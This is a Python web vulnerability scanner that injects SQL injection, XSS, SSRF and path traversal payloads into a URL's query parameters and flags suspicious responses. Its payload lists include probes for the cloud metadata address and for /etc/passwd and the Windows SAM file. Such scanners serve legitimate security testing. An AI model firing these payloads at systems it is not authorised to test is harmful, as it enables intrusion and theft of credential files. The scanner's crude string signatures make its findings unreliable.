"""
web_vuln_scanner.py - Web vulnerability scanner for SQLi, XSS, SSRF, LFI checks.
Usage: python scanner/web_vuln_scanner.py --url https://target.com/page.php?id=1
"""
import argparse, requests, urllib3, re
from urllib.parse import urlparse, parse_qs, urljoin

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

PAYLOADS = {
    "sqli": [
        "' OR '1'='1", "' OR 1=1--", "' UNION SELECT NULL--",
        "1' AND 1=1--", "1' AND 1=2--", "' OR 'x'='x",
    ],
    "xss": [
        "<script>alert(1)</script>", "javascript:alert(1)",
        "<img src=x onerror=alert(1)>", "<svg onload=alert(1)>",
        "'\"><script>alert(1)</script>",
    ],
    "ssrf": [
        "http://localhost/", "http://127.0.0.1/", "http://169.254.169.254/",
        "http://[::1]/", "http://internal.local/",
    ],
    "lfi": [
        "../../../etc/passwd", "..\\..\\..\\windows\\system32\\config\\sam",
        "../../../../etc/passwd%00", "/etc/passwd",
        "....//....//....//etc/passwd",
    ],
}

SIGNATURES = {
    "sqli": ["sql syntax", "mysql", "postgresql", "oracle", "sqlite", "syntax error", "unterminated"],
    "lfi": ["root:x:", "[boot loader]", "root:#", "windows"],
    "ssrf": ["ami", "meta-data", "instance-id", "aws"],
}

REFLECTED_PATTERNS = ["<script>", "javascript:", "<img", "<svg", "alert(", "onerror=", "onload="]


def check_sqli(url, params):
    findings = []
    baseline = None
    for payload in PAYLOADS["sqli"]:
        try:
            test_params = dict(params)
            for k in test_params:
                test_params[k] = payload
            r = requests.get(url, params=test_params, timeout=10, verify=False)
            body_lower = r.text.lower()
            if any(sig in body_lower for sig in SIGNATURES["sqli"]):
                findings.append(f"  [!] SQL injection triggered: {payload}")
            if baseline is None:
                baseline = (r.status_code, len(r.text))
            elif r.status_code != baseline[0] or abs(len(r.text) - baseline[1]) > 500:
                findings.append(f"  [!] Anomalous response for: {payload}")
        except requests.RequestException:
            pass
    return findings


def check_xss(url, params):
    findings = []
    for payload in PAYLOADS["xss"]:
        try:
            test_params = dict(params)
            for k in test_params:
                test_params[k] = payload
            r = requests.get(url, params=test_params, timeout=10, verify=False)
            if payload in r.text:
                findings.append(f"  [!] XSS reflected: {payload}")
        except requests.RequestException:
            pass
    return findings


def check_ssrf(url, params):
    findings = []
    for payload in PAYLOADS["ssrf"]:
        try:
            test_params = dict(params)
            for k in test_params:
                test_params[k] = payload
            r = requests.get(url, params=test_params, timeout=10, verify=False)
            body_lower = r.text.lower()
            if any(sig in body_lower for sig in SIGNATURES["ssrf"]):
                findings.append(f"  [!] SSRF possible via: {payload}")
        except requests.RequestException:
            pass
    return findings


def check_lfi(url, params):
    findings = []
    for payload in PAYLOADS["lfi"]:
        try:
            test_params = dict(params)
            for k in test_params:
                test_params[k] = payload
            r = requests.get(url, params=test_params, timeout=10, verify=False)
            body_lower = r.text.lower()
            if any(sig in body_lower for sig in SIGNATURES["lfi"]):
                findings.append(f"  [!] LFI triggered: {payload}")
        except requests.RequestException:
            pass
    return findings


def scan(url, tests=None):
    parsed = urlparse(url)
    if not parsed.query:
        print("[*] No query parameters found — use a URL with ?param=value")
        return {}

    params = {k: v[0] for k, v in parse_qs(parsed.query).items()}
    base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
    tests = tests or ["sqli", "xss", "ssrf", "lfi"]

    results = {}
    print(f"[*] Scanning {base}")
    print(f"[*] Parameters: {params}")

    for test in tests:
        print(f"\n[*] Testing {test.upper()}...")
        if test == "sqli":
            results["sqli"] = check_sqli(base, params)
        elif test == "xss":
            results["xss"] = check_xss(base, params)
        elif test == "ssrf":
            results["ssrf"] = check_ssrf(base, params)
        elif test == "lfi":
            results["lfi"] = check_lfi(base, params)

        findings = results.get(test, [])
        if findings:
            for f in findings:
                print(f)
        else:
            print("  [~] No obvious vulnerabilities found")

    return results


if __name__ == "__main__":
    p = argparse.ArgumentParser(description="Web vulnerability scanner")
    p.add_argument("--url", required=True, help="Target URL with query params, e.g. http://target.com/page?id=1")
    p.add_argument("--tests", default="sqli,xss,ssrf,lfi", help="Comma-separated tests to run")
    args = p.parse_args()

    tests = [t.strip() for t in args.tests.split(",")]
    results = scan(args.url, tests)

    vuln_count = sum(len(v) for v in results.values())
    print(f"\n[*] Scan complete — {vuln_count} finding(s)")
